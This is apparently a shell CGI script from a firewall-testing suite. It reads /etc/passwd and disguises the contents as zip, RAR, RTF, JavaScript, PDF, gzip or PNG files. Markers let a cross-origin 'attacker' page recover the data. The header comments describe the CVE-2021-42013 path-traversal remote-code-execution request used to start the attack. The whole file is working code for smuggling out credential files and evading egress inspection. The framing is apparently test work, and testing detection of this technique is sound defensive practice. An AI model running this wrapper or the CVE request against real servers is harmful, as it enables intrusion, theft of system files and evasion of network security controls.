#!/bin/sh
# wrap.cgi — server-side "output smuggler" for Technique 5 (Use of Legitimate
# File Types for Smuggled Output), Category 1 browser-native suite.
#
# The browser page first fires the REAL CVE-2021-42013 RCE (POST
# /cgi-bin/.%%32%65/.../bin/sh, body `echo;id`) to prove the input vector
# executes; then it fetches this CGI to receive the SAME exfiltrated file
# (/etc/passwd) wrapped inside a legitimate file type. The wrapping happens
# SERVER-SIDE so the bytes an egress NGFW inspects are a plausible zip / rar /
# RTF / JS / image file, never a plaintext password file.
#
# Query args:
#   type=<txt|zip|rar|rtf|js|mime|pdf|gzip|png>   which legitimate file type to wrap in
#   benign=1                                      wrap fptest.html instead of /etc/passwd
#                                                 (false-positive / no-leak mode)
#
# CORS is enabled so a payload page hosted on the attacker origin (:8090) can
# read the wrapped output cross-origin.
set -u

QUERY="${QUERY_STRING:-}"

case "$QUERY" in
    *benign=1*) SRC="/usr/local/apache2/htdocs/fptest.html" ;;
    *)          SRC="/etc/passwd" ;;
esac

case "$QUERY" in
    *type=txt*)   TYPE="txt" ;;
    *type=zip*)   TYPE="zip" ;;
    *type=rar*)   TYPE="rar" ;;
    *type=rtf*)   TYPE="rtf" ;;
    *type=js*)    TYPE="js" ;;
    *type=mime*)  TYPE="mime" ;;
    *type=pdf*)   TYPE="pdf" ;;
    *type=gzip*)  TYPE="gzip" ;;
    *type=png*)   TYPE="png" ;;
    *)            TYPE="txt" ;;
esac

# Stable ASCII markers the client reconstructor searches for. Deliberately
# look like plausible file-content tokens so the container "file" remains
# plausible to a casual/machine inspector that does not decode.
START="__P4YLOAD_START__"
END="__P4YLOAD_END__"

cat_content() {
    # mirror of the RCE's `cat /etc/passwd` read: same file, same daemon user
    cat "$SRC"
}

CORS="Access-Control-Allow-Origin: *"
EXPOSE="Access-Control-Expose-Headers: Content-Type"

case "$TYPE" in
    txt)
        printf 'Content-Type: text/plain; charset=utf-8\r\n%s\r\n%s\r\n\r\n' "$CORS" "$EXPOSE"
        cat_content
        ;;
    zip)
        # spoofed stored zip: PK\x03\x04 local header + marker-wrapped payload + PK\x05\x06 EOCD
        printf 'Content-Type: application/zip\r\n%s\r\n%s\r\n\r\n' "$CORS" "$EXPOSE"
        printf 'PK\x03\x04'
        printf '\x14\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00'
        printf 'passwd.txt'
        printf '%s' "$START"
        cat_content
        printf '%s' "$END"
        printf 'PK\x05\x06\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00'
        ;;
    rar)
        # spoofed rar: Rar! magic + marker-wrapped payload
        printf 'Content-Type: application/x-rar-compressed\r\n%s\r\n%s\r\n\r\n' "$CORS" "$EXPOSE"
        printf 'Rar!\x1a\x07\x00'
        printf '%s' "$START"
        cat_content
        printf '%s' "$END"
        ;;
    rtf)
        # real RTF container: control words + \pard block holding the payload
        printf 'Content-Type: application/msword\r\n%s\r\n%s\r\n\r\n' "$CORS" "$EXPOSE"
        printf '{\\rtf1\\ansi\\deff0 {\\fonttbl {\\f0 Courier;}}\\f0\\pard '
        printf '\\b %s' "$START"
        cat_content | sed 's/\\/\\\\/g; s/{/\\{/g; s/}/\\}/g; s/^/\\par /'
        printf ' %s\\b0\\par}' "$END"
        ;;
    js)
        # javascript "output file": payload embedded as a string literal
        printf 'Content-Type: application/javascript\r\n%s\r\n%s\r\n\r\n' "$CORS" "$EXPOSE"
        printf '/* %s */\n' "$START"
        printf 'var _out = "'
        cat_content | sed 's/\\/\\\\/g; s/"/\\"/g'
        printf '";\n/* %s */\n' "$END"
        ;;
    mime)
        # mime mismatch: image/png content-type, password-file body (PNG magic + payload)
        printf 'Content-Type: image/png\r\n%s\r\n%s\r\n\r\n' "$CORS" "$EXPOSE"
        printf '\x89PNG\r\n\x1a\n'
        printf '%s' "$START"
        cat_content
        printf '%s' "$END"
        ;;
    pdf)
        # spoofed PDF 1.4: %PDF header + minimal catalog/pages + payload in a stream
        printf 'Content-Type: application/pdf\r\n%s\r\n%s\r\n\r\n' "$CORS" "$EXPOSE"
        printf '%%PDF-1.4\n'
        printf '1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj\n'
        printf '2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj\n'
        printf '3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 612 792]'
        printf '/Contents 4 0 R>>endobj\n'
        printf '4 0 obj<</Length 5 0 R>>stream\n'
        printf '%s' "$START"
        cat_content
        printf '%s' "$END"
        printf '\nendstream\nendobj\n'
        printf '5 0 obj<</Length 0>>endobj\n'
        printf 'trailer<</Root 1 0 R>>\n%%%%EOF\n'
        ;;
    gzip)
        # real gzip stream: gzip -c of the marker-wrapped payload
        printf 'Content-Type: application/gzip\r\n%s\r\n%s\r\n\r\n' "$CORS" "$EXPOSE"
        {
            printf '%s' "$START"
            cat_content
            printf '%s' "$END"
        } | gzip -c
        ;;
    png)
        # spoofed-but-structured PNG: real IHDR + the payload in a tEXt chunk
        # so the container parses as a valid PNG with a text field carrying the
        # exfiltrated content (a "text chunk" steganographic-looking variant).
        printf 'Content-Type: image/png\r\n%s\r\n%s\r\n\r\n' "$CORS" "$EXPOSE"
        printf '\x89PNG\r\n\x1a\n'
        # IHDR: width=1 height=1 bitdepth=8 colortype=6 (RGBA)
        printf '\x00\x00\x00\x0dIHDR'
        printf '\x00\x00\x00\x01\x00\x00\x00\x01\x08\x06\x00\x00\x00'
        printf '\x1f\x15\xc4\x89'
        # tEXt chunk keyword "Comment" + NUL + marker-wrapped payload
        printf '\x00\x00\x00\x00tEXtComment\x00'
        printf '%s' "$START"
        cat_content
        printf '%s' "$END"
        printf '\x00\x00\x00\x00'
        printf 'IEND\xae\x42\x60\x82'
        ;;
esac